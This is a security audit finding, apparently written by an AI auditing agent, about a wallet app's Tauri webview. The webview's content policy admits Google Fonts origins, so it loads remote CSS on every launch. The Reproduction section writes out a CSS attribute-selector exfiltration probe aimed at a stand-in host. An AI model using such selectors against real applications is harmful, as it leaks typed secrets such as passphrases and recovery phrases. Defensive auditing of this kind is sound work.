# Privileged webview's CSP admits third-party Google Fonts origins, and the bundled page loads remote CSS on every launch

**Severity**: Info
**Impact**: The webview that can call `walletd_rpc` with the operator cookie, and that displays the passphrase and recovery-phrase fields, loads and applies a stylesheet from `https://fonts.googleapis.com` and fonts from `https://fonts.gstatic.com` on every launch. Whoever controls those origins can restyle the wallet UI and run CSS selector probes against the DOM. No script runs, and no exfiltration target outside Google is admitted, so there is no known attack inside the threat model today.
**Validation Status**: Plausible
**Location**: `wallet/ui/src-tauri/tauri.conf.json` (`app.security.csp`); `wallet/ui/index.html` lines 7-12
**Found by agent:** sub-property-auditor, batch = security-properties.md "Privileged webview loads only trusted local content" (A), with B/C/D of the same subtree
**Violates security property:** `security-properties.md#walletd-local-api-authentication-and-authorization/front-end-and-proxy-layers-do-not-widen-the-operator-credential/privileged-webview-loads-only-trusted-local-content`
**In scope of audit?** Yes. This is a hint-quality finding: the sub-property says the CSP admits "no remote or third-party origin", and as written that claim is false. Severity is Info because the admitted directives cannot run script, and the only parties able to inject content are Google, or someone who breaks TLS to Google.

## Description
The sub-property requires that the privileged webview load only bundled content, under a CSP that admits no remote or third-party origin. The release CSP is:

```
default-src 'self'; script-src 'self';
style-src 'self' 'unsafe-inline' https://fonts.googleapis.com;
font-src 'self' https://fonts.gstatic.com;
img-src 'self' data:; connect-src 'self' ipc: http://ipc.localhost;
object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'none'
```

The bundled `index.html` (copied into `dist/` and served from the Tauri asset protocol) uses that allowance:

```html
<link rel="preconnect" href="https://fonts.googleapis.com" />
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin />
<link href="https://fonts.googleapis.com/css2?family=Fraunces:...&family=Hanken+Grotesk:...&family=IBM+Plex+Mono:...&display=swap" rel="stylesheet" />
```

So every launch of the shell fetches a stylesheet from a third party and applies it, with `'unsafe-inline'` styles also allowed, in the same document that:
- holds `window.__TAURI_INTERNALS__.invoke`, which reaches `walletd_rpc`, `biometric_unlock` and `biometric_remember` (`src-tauri/src/main.rs:69-115, 224-233`);
- renders the passphrase input, the recovery-phrase entry and the exported recovery phrase.

What the allowance does not permit: script (`script-src 'self'`, no `'unsafe-inline'`/`'unsafe-eval'`), frames (`default-src 'self'`), connections (`connect-src`), or image beacons to other hosts (`img-src 'self' data:`). CSS from the admitted origin can therefore only:
- restyle or hide UI elements, including the send-review and handoff confirmation screens the operator reads before approving;
- use attribute selectors with `url()` font loads (`font-src https://fonts.gstatic.com`) as a side channel back to Google's font host. React keeps the `value` attribute of controlled inputs in sync, so selectors of the form `input[value^="..."]` are a known CSS exfiltration technique, but the only reachable sink is `fonts.gstatic.com`.

## Attack Scenario and Steps
No attack exists inside the stated adversary model:
1. The network adversary cannot change the stylesheet. It is fetched over HTTPS with WebPKI validation, which the threat model does not let it break.
2. A local unprivileged user cannot influence the fetch.
3. Only the origin operator (or a CA compromise or mis-issuance) could serve a hostile stylesheet. That would let it restyle the confirmation UI (for example, hide or replace the displayed recipient on the review screen) and probe input values through font-loading side channels, with results sent to `fonts.gstatic.com`.

**Attack Requirements and Assumptions:**
- Control of `fonts.googleapis.com` / `fonts.gstatic.com` responses, or a trusted-CA compromise. Both are outside the threat model.
- Realistic impact today: privacy (every launch tells Google and network observers that this host runs the Specie wallet) and a widened trust base for the operator UI.

## Impact on Users
No direct loss under the stated adversary. The UI that the operator uses to review payments and handle the recovery phrase trusts a third-party origin for its presentation layer. This is contrary to the documented intent ("loads only bundled content"). A future relaxation of `img-src`/`connect-src`, or the addition of another third-party style host, would turn this into a real exfiltration path. Each launch also discloses wallet use to a third party.

## Technical Details / Code Analysis
- `wallet/ui/src-tauri/tauri.conf.json`, `app.security.csp`: quoted above. `style-src` and `font-src` name `https://fonts.googleapis.com` and `https://fonts.gstatic.com`.
- `wallet/ui/index.html:7-12`: remote `<link rel="stylesheet">` to `fonts.googleapis.com`. Vite copies `index.html` into `dist/` (the `frontendDist`) without inlining remote CSS.
- `wallet/ui/src-tauri/src/main.rs:224-233`: all six commands are registered on the app with no capability restriction (see the related Info issue `tauri-walletd-rpc-forwards-every-method-without-allowlist-or-capability-acl`). Any content applied to the main window therefore shares a document with the command bridge.
- No `dangerouslySetInnerHTML`, `innerHTML`, `eval`, `new Function`, `window.open` or `href=` sinks exist under `wallet/ui/src` (grep, excluding tests). Script injection is not currently possible, which is why this stays Info.

## Reproduction
None (no build tools in this container). To confirm: `npm run build` in `wallet/ui`, then `grep -n fonts.googleapis dist/index.html`. Run the release shell with a network monitor (or `HTTPS_PROXY` pointing at an inspecting proxy with its CA trusted) and observe the stylesheet and font fetches at startup. To test the impact ceiling, serve a modified stylesheet through that proxy containing `input[value^="a"]{background:url(https://example.com/a)}` and `@font-face{src:url(https://fonts.gstatic.com/probe)}`. The first should be blocked by `img-src`, and the second should be attempted.

## Recommendations
Self-host the three font families: put the `woff2` files and the `@font-face` CSS under `src/` so Vite bundles them. Remove the `<link>` tags. Tighten the CSP to `style-src 'self' 'unsafe-inline'; font-src 'self'`, so the privileged webview admits no third-party origin.

## Validation Information
[This section is to be filled in only by the issue-validator agent]

DO NOT DEVIATE FROM THIS TEMPLATE (`docs/SECURITY-ISSUE-TEMPLATE.md`).
LEAVE THIS MESSAGE IN PLACE SO THAT ALL AGENTS KNOW NOT TO DEVIATE FROM THIS TEMPLATE (`docs/SECURITY-ISSUE-TEMPLATE.md`).
